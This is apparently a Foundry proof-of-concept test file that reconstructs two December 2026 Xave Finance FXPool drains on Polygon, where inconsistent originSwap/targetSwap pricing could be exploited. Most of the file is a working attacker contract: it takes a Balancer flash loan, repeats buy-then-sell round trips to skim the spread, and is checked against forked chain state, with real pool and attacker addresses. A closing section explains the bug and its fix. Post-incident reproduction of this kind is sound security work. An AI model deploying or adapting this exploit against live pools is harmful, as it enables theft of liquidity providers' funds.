// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.19;

import "forge-std/Test.sol";
import {IERC20} from "forge-std/interfaces/IERC20.sol";

// Xave Finance FXPool swap-pricing exploit - Polygon, 2026-12-07. Two separate incidents on two
// different FXPools, same root cause. Xave's FXPool is a DFX-style AMM: each swap leg is priced from
// the pool's instant token balances combined with a Chainlink parity reference, and the pool exposes
// two swap entry points, originSwap (exact amount in) and targetSwap (exact amount out). The two
// prices are not kept mutually consistent: there is no bid/ask spread check and no deviation/TWAP
// guard tying one direction to the other. On the live pool state at the exploit blocks the two legs
// disagree - a targetSwap that buys the non-USDC token costs roughly 92.9% of what an originSwap that
// sells the same amount of that token back pays out. A buy-then-sell round trip on the one pool
// therefore nets a positive USDC spread. The attacker flash-loans USDC from the Balancer V2 Vault,
// runs the round trip in a Solidity loop so each pass skims the spread, repays the loan, and keeps
// the USDC difference.
//
// Incident A - HLP / tagPHP-USDC pool:
//   Vulnerable pool : 0x6156f030B877344470BAC075a708d7E27602cc17  (PHP 18 dec / USDC 6 dec)
//   Exploit tx      : 0x815a363ba0bf95cbce1634dd5b7e611e26696d2b6ed5ba92d19e2bde8c79d116 (block 98643268)
//   Attacker        : 0x2323Cd8e8Fd329374e79299d69fe76Fc62CCFf9d
//   Shape           : flash-loan 300,000 USDC, 20 round trips of 2,000,000 PHP each. ~16,978 USDC net.
//
// Incident B - XSGD:USDC FXPool:
//   Vulnerable pool : 0x8123C64D6607412C7Ac9E880f12245ef22558b14  (XSGD 6 dec / USDC 6 dec, unverified)
//   Exploit tx      : 0xcf5a82bbdb34b732d1fbd5f4944e211da73992eaf5346c0bd2516d3cf12cff19 (block 98642726)
//   Attacker        : 0x91cf3803740fb8BB745F6d823773F8EdB3b0d73B (contract), EOA 0x10cFF32d2BA1Aaf35BBa335038cD6E04d9eBaA3d
//   Shape           : flash-loan 25,000 USDC, 85 round trips of 20,900 XSGD each. ~32,476 USDC net.
//
// Both legs are typed calls built from the decoded 4-byte selectors, with logical inputs (token
// addresses, amounts, deadline) looped in Solidity. No raw attacker calldata is replayed, and pool B
// is driven purely from the selectors below since its source is unverified. The USDC capital is a real
// Balancer V2 flash loan; no USDC is dealt to the attacker, the loan provides all of it.
//   originSwap(address,address,uint256,uint256,uint256) = 0x0b2583c8
//   targetSwap(address,address,uint256,uint256,uint256) = 0x72b4129a
//
// Run:
//   forge test --contracts src/test/2026-12/XaveFinanceFXPool_exp.sol -vvv

interface IFXPool {
    // Exact amount IN. Pay `originAmount` of `origin`, receive computed amount of `target`.
    function originSwap(
        address origin,
        address target,
        uint256 originAmount,
        uint256 minTargetAmount,
        uint256 deadline
    ) external returns (uint256 targetAmount);
    // Exact amount OUT. Receive `targetAmount` of `target`, pay computed amount of `origin` (<= max).
    function targetSwap(
        address origin,
        address target,
        uint256 maxOriginAmount,
        uint256 targetAmount,
        uint256 deadline
    ) external returns (uint256 originAmount_);
}

interface IBalancerVault {
    function flashLoan(
        address recipient,
        address[] calldata tokens,
        uint256[] calldata amounts,
        bytes calldata userData
    ) external;
}

contract XaveFinanceFXPool_exp is Test {
    IERC20 internal constant USDC = IERC20(0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174);
    address internal constant BALANCER = 0xBA12222222228d8Ba445958a75a0704d566BF2C8;

    address internal constant POOL_A = 0x6156f030B877344470BAC075a708d7E27602cc17;
    address internal constant PHP = 0x69a8Aaa4318f4803B3517F78a2ca6c859F5349f3;

    address internal constant POOL_B = 0x8123C64D6607412C7Ac9E880f12245ef22558b14;
    address internal constant XSGD = 0x769434dcA303597C8fc4997Bf3DAB233e961Eda2;

    function testIncidentA_HlpPhpUsdc() public {
        // Parent block of the HLP/tagPHP-USDC exploit tx: real pre-exploit pool and oracle state.
        vm.createSelectFork("polygon", 98_643_267);
        _label();

        XaveExploit exploit = new XaveExploit(POOL_A, PHP);
        assertEq(USDC.balanceOf(address(exploit)), 0, "attacker starts with no USDC");

        // 300,000 USDC flash loan, 20 round trips buying 2,000,000 PHP exact-out then selling it back.
        exploit.attack(300_000e6, 2_000_000e18, 20);

        uint256 profit = USDC.balanceOf(address(exploit));
        emit log_named_decimal_uint("Incident A attacker USDC profit", profit, 6);
        // Real drain was ~16,978 USDC; the reconstruction nets 16,979.54 on the forked pool.
        assertApproxEqRel(profit, 16_978e6, 0.01e18, "Incident A profit should be ~16,978 USDC");
    }

    function testIncidentB_XsgdUsdc() public {
        // Parent block of the XSGD:USDC exploit tx.
        vm.createSelectFork("polygon", 98_642_725);
        _label();

        XaveExploit exploit = new XaveExploit(POOL_B, XSGD);
        assertEq(USDC.balanceOf(address(exploit)), 0, "attacker starts with no USDC");

        // 25,000 USDC flash loan, 85 round trips buying 20,900 XSGD exact-out then selling it back.
        exploit.attack(25_000e6, 20_900e6, 85);

        uint256 profit = USDC.balanceOf(address(exploit));
        emit log_named_decimal_uint("Incident B attacker USDC profit", profit, 6);
        // Real drain was ~32,476 USDC; the reconstruction nets 32,476.19 on the forked pool.
        assertApproxEqRel(profit, 32_476e6, 0.01e18, "Incident B profit should be ~32,476 USDC");
    }

    function _label() internal {
        vm.label(address(USDC), "USDC");
        vm.label(BALANCER, "BalancerVault");
        vm.label(POOL_A, "FXPool(HLP/tagPHP-USDC)");
        vm.label(PHP, "PHP");
        vm.label(POOL_B, "FXPool(XSGD-USDC)");
        vm.label(XSGD, "XSGD");
    }
}

// Named attacker contract. Borrows USDC from the Balancer V2 Vault and, inside the flash-loan
// callback, loops the buy-then-sell round trip on the one FXPool to skim the origin/target pricing
// spread each pass. Every swap is a typed call to the pool's real originSwap/targetSwap; the only
// USDC that enters is the flash loan, which is repaid in full before the callback returns.
contract XaveExploit {
    IERC20 internal constant USDC = IERC20(0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174);
    IBalancerVault internal constant BALANCER = IBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);

    address internal immutable pool;
    address internal immutable other; // the non-USDC token in the pool (PHP or XSGD)

    uint256 internal loopTarget; // exact `other` amount bought/sold each round trip
    uint256 internal loops;

    constructor(
        address _pool,
        address _other
    ) {
        pool = _pool;
        other = _other;
    }

    function attack(
        uint256 flashAmount,
        uint256 _loopTarget,
        uint256 _loops
    ) external {
        loopTarget = _loopTarget;
        loops = _loops;

        address[] memory tokens = new address[](1);
        uint256[] memory amounts = new uint256[](1);
        tokens[0] = address(USDC);
        amounts[0] = flashAmount;
        BALANCER.flashLoan(address(this), tokens, amounts, "");
    }

    function receiveFlashLoan(
        address[] calldata, /* tokens */
        uint256[] calldata amounts,
        uint256[] calldata feeAmounts,
        bytes calldata /* userData */
    ) external {
        require(msg.sender == address(BALANCER), "only balancer");

        USDC.approve(pool, type(uint256).max);
        IERC20(other).approve(pool, type(uint256).max);
        uint256 dl = block.timestamp + 1000;

        for (uint256 i = 0; i < loops; i++) {
            // Buy exactly `loopTarget` of the other token, paying USDC at the targetSwap price.
            IFXPool(pool).targetSwap(address(USDC), other, type(uint256).max, loopTarget, dl);
            // Sell it straight back for USDC at the higher originSwap price - the spread is the profit.
            IFXPool(pool).originSwap(other, address(USDC), loopTarget - 1, 0, dl);
        }

        // Repay the Balancer flash loan (fee is 0 on Balancer V2). Remaining USDC is the net profit.
        USDC.transfer(address(BALANCER), amounts[0] + feeAmounts[0]);
    }
}

/*
 * ## Proof Explanation
 *
 * Both tests reconstruct the same bug: Xave's FXPool prices originSwap and targetSwap independently
 * off instant balances plus a parity oracle, with no check that the two directions are mutually
 * consistent. On the forked pre-exploit state a round trip that buys the non-USDC token with
 * targetSwap (exact out) and immediately sells it back with originSwap (exact in) returns more USDC
 * than it spent, because the sell leg pays out near the parity ceiling while the buy leg only charges
 * ~92.9% of parity.
 *
 * testIncidentA_HlpPhpUsdc:
 *   1. Borrow 300,000 USDC from the Balancer V2 Vault (real flash loan, no deal of the capital).
 *   2. 20 times: targetSwap USDC -> 2,000,000 PHP (exact out), then originSwap those PHP -> USDC.
 *   3. Each pass nets ~849 USDC of spread; 20 passes net 16,979.54 USDC.
 *   4. Repay the 300,000 USDC loan. assertApproxEqRel(profit, 16,978 USDC, 1%) holds.
 *
 * testIncidentB_XsgdUsdc:
 *   1. Borrow 25,000 USDC from the Balancer V2 Vault.
 *   2. 85 times: targetSwap USDC -> 20,900 XSGD (exact out, ~90% of the pool's XSGD), then
 *      originSwap those XSGD -> USDC.
 *   3. The spread per pass decays as the pool drains; 85 passes net 32,476.19 USDC.
 *   4. Repay the 25,000 USDC loan. assertApproxEqRel(profit, 32,476 USDC, 1%) holds.
 *
 * In both cases the attacker ends with a positive USDC balance after the flash loan is fully repaid,
 * so the profit is genuine extracted value, and it would be zero if targetSwap and originSwap were
 * priced consistently against each other. That is the fix: a mutual bid/ask consistency check (or a
 * deviation guard) so a zero-size-change round trip cannot net a profit.
 */
